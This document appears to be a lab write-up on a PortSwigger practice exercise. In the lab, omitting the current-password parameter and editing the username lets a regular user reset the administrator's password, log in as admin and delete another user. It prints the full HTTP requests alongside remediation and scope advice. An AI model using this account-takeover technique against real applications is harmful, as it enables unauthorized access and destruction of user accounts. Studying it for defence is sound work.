# Weak Isolation on Dual-Use Endpoint

**Difficulty:** Practitioner  
**Category:** Business Logic Vulnerability / Broken Access Control  
**Platform:** PortSwigger Web Security Academy  
**Status:** Solved

---

## 1. Vulnerability Overview

This lab demonstrates a broken access control vulnerability caused by weak isolation between two different password-management workflows handled by the same endpoint.

The application uses the following endpoint for password changes:

`POST /my-account/change-password`

It supports two different workflows:

1. Regular users changing their own passwords by providing their current password.
2. Privileged users changing account passwords without providing the current password.

However, the application makes a flawed assumption about the requester's privilege level based on the presence or absence of the `current-password` parameter.

As a result, an authenticated regular user can omit this parameter and manipulate the `username` parameter to change another user's password, including the administrator's password.

This allows an attacker to take over the administrator account and access privileged functionality.

## 2. Initial Reconnaissance

I logged in using the provided credentials:

- Username: `wiener`
- Password: `peter`

After authentication, I navigated to the My Account page and inspected its HTML source.

The page contained two account-management forms:

- Change email
- Change password

The password-change form revealed several interesting parameters:

```html
<form id="change-password"
      action="/my-account/change-password"
      method="POST">

    <input type="hidden" name="csrf" value="...">

    <input name="username" value="wiener">

    <input type="password" name="current-password">

    <input type="password" name="new-password-1">

    <input type="password" name="new-password-2">

    <button type="submit">Change password</button>
</form>
```

### Initial Observations

- The `username` parameter is editable rather than being a fixed server-side account identity.
- The `current-password` parameter is included in the regular user's password-change form.
- The endpoint accepts the new password through two parameters that must match.

**Investigation hypothesis:** The endpoint might handle different password-management workflows depending on the submitted parameters.

I decided to investigate whether the current-password validation was actually enforced server-side.

## 3. Source & Sink Identification

### Sources

**1. `username`**

A user-controlled parameter that determines which account's password is targeted.

**2. `current-password`**

An optional-looking parameter that influences which password-management workflow the application follows.

**3. `new-password-1` and `new-password-2`**

User-controlled values containing the proposed new password.

### Sink

The password-update functionality behind:

`POST /my-account/change-password`

Ultimately, this operation modifies the password associated with the selected account.

The security issue occurs because the application does not properly isolate the privileged password-reset functionality from regular authenticated users.

## 4. Vulnerable Code Analysis

The observed behavior is consistent with application logic similar to the following conceptual example:

```python
if current_password_is_provided:
    verify_current_password()
    change_user_password()
else:
    change_password_for_specified_username()
```

The second workflow is intended for privileged account-management functionality.

However, the application fails to verify whether the authenticated requester actually has the required administrative privileges before allowing this workflow.

Consequently, the absence of `current-password` becomes a way to reach privileged functionality.

**Root Cause:**

The application treats the presence or absence of a request parameter as an indication of the user's privilege level instead of independently verifying authorization on the server side.

*Note: This is a conceptual representation of the observed behavior, not the application's actual source code.*

## 5. Proof of Concept (PoC)

### Step 1: Capture the Normal Password-Change Request

After logging in as Wiener, I submitted a password-change request.

```http
POST /my-account/change-password HTTP/1.1
Host: <LAB-HOST>
Content-Type: application/x-www-form-urlencoded
Cookie: session=<WIENER-SESSION>

csrf=<VALID-CSRF-TOKEN>&username=wiener&current-password=peter&new-password-1=abc&new-password-2=abc
```

**Response:**

```http
HTTP/1.1 200 OK
```

The response displayed:

```text
Password changed successfully!
```

This confirmed that the normal password-change workflow was functioning.

### Step 2: Test Without the Current Password

Next, I modified the request by completely removing the `current-password` parameter.

```http
POST /my-account/change-password HTTP/1.1
Host: <LAB-HOST>
Content-Type: application/x-www-form-urlencoded
Cookie: session=<WIENER-SESSION>

csrf=<VALID-CSRF-TOKEN>&username=wiener&new-password-1=peter&new-password-2=peter
```

**Response:**

```http
HTTP/1.1 200 OK
```

The server again returned:

```text
Password changed successfully!
```

This was an important finding.

The application accepted the password-change request even though the current password was not supplied.

### Step 3: Change the Administrator's Password

After confirming that the parameter could be omitted, I modified the `username` value from `wiener` to `administrator`.

The request was:

```http
POST /my-account/change-password HTTP/1.1
Host: <LAB-HOST>
Content-Type: application/x-www-form-urlencoded
Cookie: session=<WIENER-SESSION>

csrf=<VALID-CSRF-TOKEN>&username=administrator&new-password-1=peter&new-password-2=peter
```

Notice that:

- The authenticated session still belonged to Wiener.
- The target username was changed to `administrator`.
- The `current-password` parameter was completely absent.
- Both new-password parameters contained the same value.

**Response:**

```http
HTTP/1.1 200 OK
```

Response body:

```html
<p>Password changed successfully!</p>
```

This confirmed that the administrator's password could be changed using an ordinary user's authenticated session.

### Step 4: Authenticate as Administrator

I logged out of Wiener and attempted to log in using the new administrator credentials:

```http
POST /login HTTP/1.1
Host: <LAB-HOST>
Content-Type: application/x-www-form-urlencoded

csrf=<VALID-CSRF-TOKEN>&username=administrator&password=peter
```

**Response:**

```http
HTTP/1.1 302 Found
Location: /my-account?id=administrator
```

The redirect confirmed successful authentication.

After accessing the administrator's account page, the application displayed the Admin panel link.

The administrator account had been successfully compromised.

### Step 5: Access the Admin Panel

I navigated to:

```http
GET /admin HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<ADMIN-SESSION>
```

The administrator panel displayed the available users, including:

- wiener
- carlos

Each account had a corresponding Delete link.

### Step 6: Delete Carlos

I accessed the following endpoint:

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<ADMIN-SESSION>
```

**Response:**

```http
HTTP/1.1 302 Found
Location: /admin
```

After following the redirect, the administrator panel displayed:

```text
User deleted successfully!
```

The user Carlos was no longer present in the user list.

**Result: Lab Solved.**

## 6. Payload Breakdown

| Parameter | Purpose |
|---|---|
| `csrf` | Valid CSRF token required by the application |
| `username` | Identifies the account whose password will be changed |
| `current-password` | Current password required by the regular password-change workflow |
| `new-password-1` | Proposed new password |
| `new-password-2` | Password confirmation |

### Critical Modification

Normal request:

```text
username=wiener
&current-password=peter
&new-password-1=abc
&new-password-2=abc
```

Modified request:

```text
username=administrator
&new-password-1=peter
&new-password-2=peter
```

Two changes made the exploit possible:

1. Removed `current-password` to reach the alternative password-management workflow.
2. Changed `username` to `administrator` to target the privileged account.

## 7. Attack Flow

```text
Authenticate as Wiener
        |
        v
Inspect My Account page
        |
        v
Identify password-change endpoint
        |
        v
Capture normal POST request
        |
        v
Remove current-password parameter
        |
        v
Observe successful password change
        |
        v
Change username to administrator
        |
        v
Administrator password changed
        |
        v
Login as administrator
        |
        v
Access /admin
        |
        v
Delete user Carlos
        |
        v
     LAB SOLVED
```

## 8. Impact

In a real application, this vulnerability could lead to:

- **Account Takeover:** An authenticated user could change another user's password without knowing their existing password.
- **Administrative Account Compromise:** An attacker could take control of an administrator account.
- **Privilege Escalation:** Ordinary users could gain access to administrative functionality.
- **Unauthorized Account Modification:** Attackers could modify accounts belonging to other users.
- **Data Integrity and Availability Impact:** Privileged access could enable unauthorized modification or deletion of application data and accounts.

The overall severity could be high or critical depending on the application's functionality, authorization boundaries, and exposed administrative operations.

## 9. Remediation

### 1. Enforce Server-Side Authorization

Never determine whether a requester is an administrator based on the presence or absence of a request parameter.

Verify the authenticated user's role and permissions on the server for every privileged operation.

### 2. Bind Password Changes to the Authenticated User

For regular users, derive the target account from the authenticated session rather than trusting a client-controlled `username` parameter.

### 3. Enforce Current Password Verification

Require the current password for normal password changes and validate it server-side.

Do not allow users to bypass this requirement by simply removing the parameter.

### 4. Separate Privileged Password-Reset Functionality

Use a dedicated administrative workflow for password resets.

The server must explicitly verify that the requester has the necessary authorization before executing the operation.

### 5. Implement Strong Authorization Checks

Authorization must be enforced at the endpoint level, regardless of which page, form, or interface initiated the request.

Hiding privileged controls from regular users is not an authorization mechanism.

### 6. Maintain Security Logging

Log sensitive account-management operations, including:

- Password changes and resets.
- Administrative account modifications.
- Failed authorization attempts.
- Changes involving privileged accounts.

## 10. Real-World Testing Notes

This lab demonstrates an important testing opportunity during account-management assessments.

In real applications, the same endpoint may support multiple workflows depending on the user's role.

However, the administrative interface may not be publicly accessible to ordinary users.

Therefore, an important part of the investigation is identifying differences between regular-user and privileged-user workflows.

### Practical Testing Approach

1. Capture regular-user account-management requests.
2. Identify parameters related to account identity and password verification.
3. Determine whether optional parameters influence server-side control flow.
4. Test missing parameters individually.
5. Compare responses when required validation parameters are omitted.
6. Check whether user-controlled account identifiers influence the target account.
7. Determine whether the same endpoint exposes functionality intended for privileged users.
8. Verify authorization boundaries using only accounts and operations permitted by the engagement scope.

**Important:** Do not change another real user's password or delete accounts during an engagement without explicit authorization. Use designated test accounts and non-destructive validation whenever possible.

## 11. Key Learning Points

1. A parameter being optional in practice does not mean its absence is safe.
2. Missing parameters can sometimes change the application's server-side execution path.
3. Client-controlled usernames must never determine authorization.
4. Multiple workflows sharing one endpoint require strict privilege separation.
5. A successful response alone is not sufficient evidence of account takeover; verify the resulting authentication state.
6. Authorization must be checked independently of request structure and frontend controls.

### Final Takeaway

The most important lesson from this lab is that **security decisions must depend on the authenticated user's actual permissions, not on assumptions made from the structure of an HTTP request.**

When testing account-management functionality, investigate not only what happens when parameters are modified, but also what happens when parameters are completely removed and the application enters a different execution path.
